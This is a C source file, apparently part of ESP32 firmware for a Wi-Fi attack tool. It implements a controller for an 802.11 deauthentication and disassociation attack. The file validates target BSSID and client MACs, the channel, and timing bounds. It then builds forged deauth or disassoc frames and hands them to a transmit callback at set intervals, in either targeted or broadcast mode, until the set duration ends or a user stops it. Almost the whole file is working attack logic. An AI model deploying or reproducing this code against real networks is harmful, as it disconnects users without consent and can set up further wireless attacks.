/*
 * deauth_ctrl.c — pure deauth/disassociation controller (deauth_ctrl.h,
 * TASKS.md AKN-0006, ADR-0057). No ESP-IDF header, no clock, no radio call:
 * the caller supplies timestamps and a TX callback. Bounds and state are
 * checked before any frame is handed out.
 */
#include "deauth_ctrl.h"

#include <string.h>

#include "akn_wifi_attack.h"

_Static_assert(DEAUTH_MAC_LEN == DOT11_ADDR_LEN,
               "controller and builder MAC lengths must agree");

static bool mac_is_zero(const deauth_mac_t *m)
{
    for (size_t i = 0; i < DEAUTH_MAC_LEN; i++) {
        if (m->a[i] != 0u) {
            return false;
        }
    }
    return true;
}

static bool mac_is_broadcast(const deauth_mac_t *m)
{
    for (size_t i = 0; i < DEAUTH_MAC_LEN; i++) {
        if (m->a[i] != 0xFFu) {
            return false;
        }
    }
    return true;
}

static bool mac_is_unicast(const deauth_mac_t *m)
{
    return !mac_is_zero(m) && (m->a[0] & 0x01u) == 0u;
}

static bool cfg_valid(const deauth_cfg_t *cfg)
{
    if (cfg->kind != DEAUTH_KIND_DEAUTH && cfg->kind != DEAUTH_KIND_DISASSOC) {
        return false;
    }
    if (cfg->channel < 1u || cfg->channel > 14u) {
        return false;
    }
    if (cfg->reason_code == 0u) {
        return false;
    }
    if (cfg->interval_ms < DEAUTH_MIN_INTERVAL_MS || cfg->interval_ms > DEAUTH_MAX_INTERVAL_MS) {
        return false;
    }
    if (cfg->duration_ms < DEAUTH_MIN_DURATION_MS || cfg->duration_ms > DEAUTH_MAX_DURATION_MS) {
        return false;
    }
    if (cfg->broadcast) {
        /* An AP-targeted broadcast uses the AP's unicast BSSID; a channel
         * broadcast carries the broadcast address in Address 2/3. */
        if (!mac_is_unicast(&cfg->bssid) && !mac_is_broadcast(&cfg->bssid)) {
            return false;
        }
    } else {
        if (!mac_is_unicast(&cfg->bssid) || !mac_is_unicast(&cfg->client)) {
            return false;
        }
        if (memcmp(cfg->bssid.a, cfg->client.a, DEAUTH_MAC_LEN) == 0) {
            return false;
        }
    }
    return true;
}

void deauth_ctrl_init(deauth_ctrl_t *c)
{
    if (c != NULL) {
        memset(c, 0, sizeof(*c));
        c->state = DEAUTH_STATE_IDLE;
        c->stop_reason = DEAUTH_STOP_NONE;
    }
}

void deauth_ctrl_reset(deauth_ctrl_t *c)
{
    deauth_ctrl_init(c);
}

akn_err_t deauth_ctrl_confirm(deauth_ctrl_t *c, const deauth_cfg_t *cfg)
{
    if (c == NULL || cfg == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    if (c->state == DEAUTH_STATE_CONFIRMED || c->state == DEAUTH_STATE_RUNNING) {
        return AKN_ERR_STATE;
    }
    if (!cfg_valid(cfg)) {
        return AKN_ERR_INVALID_ARG;
    }
    memset(c, 0, sizeof(*c));
    c->cfg = *cfg;
    c->state = DEAUTH_STATE_CONFIRMED;
    c->stop_reason = DEAUTH_STOP_NONE;
    return AKN_OK;
}

akn_err_t deauth_ctrl_start(deauth_ctrl_t *c, uint64_t now_us)
{
    if (c == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    if (c->state != DEAUTH_STATE_CONFIRMED) {
        return AKN_ERR_STATE;
    }
    c->state = DEAUTH_STATE_RUNNING;
    c->stop_reason = DEAUTH_STOP_NONE;
    c->started_us = now_us;
    c->next_due_us = now_us;
    c->last_tick_us = now_us;
    c->frames_sent = 0u;
    c->tx_calls = 0u;
    c->tx_errors = 0u;
    c->elapsed_ms = 0u;
    c->remaining_ms = c->cfg.duration_ms;
    return AKN_OK;
}

static akn_err_t stop_with(deauth_ctrl_t *c, uint64_t now_us, deauth_stop_reason_t reason)
{
    uint64_t elapsed_us = now_us >= c->started_us ? now_us - c->started_us : 0u;
    uint64_t duration_us = (uint64_t)c->cfg.duration_ms * 1000u;
    if (elapsed_us > duration_us) {
        elapsed_us = duration_us;
    }
    c->elapsed_ms = (uint32_t)(elapsed_us / 1000u);
    c->remaining_ms = c->cfg.duration_ms - c->elapsed_ms;
    c->last_tick_us = now_us;
    c->stop_reason = reason;
    c->state = DEAUTH_STATE_STOPPED;
    return AKN_OK;
}

akn_err_t deauth_ctrl_tick(deauth_ctrl_t *c, uint64_t now_us, deauth_tx_fn tx, void *ctx)
{
    if (c == NULL || tx == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    if (c->state != DEAUTH_STATE_RUNNING) {
        return AKN_ERR_STATE;
    }
    if (now_us < c->started_us) {
        return AKN_ERR_INVALID_ARG;
    }

    uint64_t elapsed_us = now_us - c->started_us;
    uint64_t duration_us = (uint64_t)c->cfg.duration_ms * 1000u;
    if (elapsed_us >= duration_us) {
        bool stalled = elapsed_us > duration_us + (uint64_t)DEAUTH_TIMEOUT_GRACE_MS * 1000u;
        return stop_with(c, now_us, stalled ? DEAUTH_STOP_TIMEOUT : DEAUTH_STOP_DONE);
    }

    c->last_tick_us = now_us;
    c->elapsed_ms = (uint32_t)(elapsed_us / 1000u);
    c->remaining_ms = (uint32_t)((duration_us - elapsed_us) / 1000u);

    if (now_us >= c->next_due_us) {
        uint8_t frame[DOT11_FRAME_MAX];
        dot11_mgmt_kind_t kind = c->cfg.kind == DEAUTH_KIND_DISASSOC ? DOT11_MGMT_DISASSOC
                                                                     : DOT11_MGMT_DEAUTH;
        dot11_mac_t bssid;
        dot11_mac_t client;
        memcpy(bssid.a, c->cfg.bssid.a, DOT11_ADDR_LEN);
        memcpy(client.a, c->cfg.client.a, DOT11_ADDR_LEN);
        const dot11_mac_t *dst = c->cfg.broadcast ? NULL : &client;
        size_t n = dot11_mgmt_build(kind, dst, &bssid, &bssid, c->cfg.reason_code, "", frame,
                                    sizeof frame);
        if (n < DOT11_HDR_LEN + DOT11_BODY_CODE_LEN || n > sizeof frame) {
            c->stop_reason = DEAUTH_STOP_ERROR;
            c->state = DEAUTH_STATE_STOPPED;
            return AKN_ERR_INVALID_ARG;
        }
        c->tx_calls++;
        akn_err_t err = tx(ctx, frame, n);
        if (err != AKN_OK) {
            c->tx_errors++;
            c->stop_reason = DEAUTH_STOP_ERROR;
            c->state = DEAUTH_STATE_STOPPED;
            return err;
        }
        c->frames_sent++;
        c->next_due_us = now_us + (uint64_t)c->cfg.interval_ms * 1000u;
    }
    return AKN_OK;
}

bool deauth_ctrl_stop(deauth_ctrl_t *c, uint64_t now_us, deauth_stop_reason_t reason)
{
    if (c == NULL) {
        return false;
    }
    if (c->state == DEAUTH_STATE_CONFIRMED) {
        c->state = DEAUTH_STATE_IDLE;
        c->stop_reason = DEAUTH_STOP_NONE;
        return true;
    }
    if (c->state != DEAUTH_STATE_RUNNING) {
        return false;
    }
    if (reason == DEAUTH_STOP_NONE) {
        reason = DEAUTH_STOP_USER;
    }
    (void)stop_with(c, now_us, reason);
    return true;
}

bool deauth_ctrl_stop_user(deauth_ctrl_t *c, uint64_t now_us)
{
    return deauth_ctrl_stop(c, now_us, DEAUTH_STOP_USER);
}

const char *deauth_state_str(deauth_state_t state)
{
    switch (state) {
        case DEAUTH_STATE_IDLE:
            return "idle";
        case DEAUTH_STATE_CONFIRMED:
            return "confirmed";
        case DEAUTH_STATE_RUNNING:
            return "running";
        case DEAUTH_STATE_STOPPED:
            return "stopped";
    }
    return "?";
}

const char *deauth_stop_reason_str(deauth_stop_reason_t reason)
{
    switch (reason) {
        case DEAUTH_STOP_NONE:
            return "none";
        case DEAUTH_STOP_DONE:
            return "done";
        case DEAUTH_STOP_USER:
            return "user";
        case DEAUTH_STOP_ERROR:
            return "error";
        case DEAUTH_STOP_TIMEOUT:
            return "timeout";
    }
    return "?";
}

const char *deauth_kind_str(deauth_kind_t kind)
{
    switch (kind) {
        case DEAUTH_KIND_DEAUTH:
            return "deauth";
        case DEAUTH_KIND_DISASSOC:
            return "disassoc";
    }
    return "unknown";
}
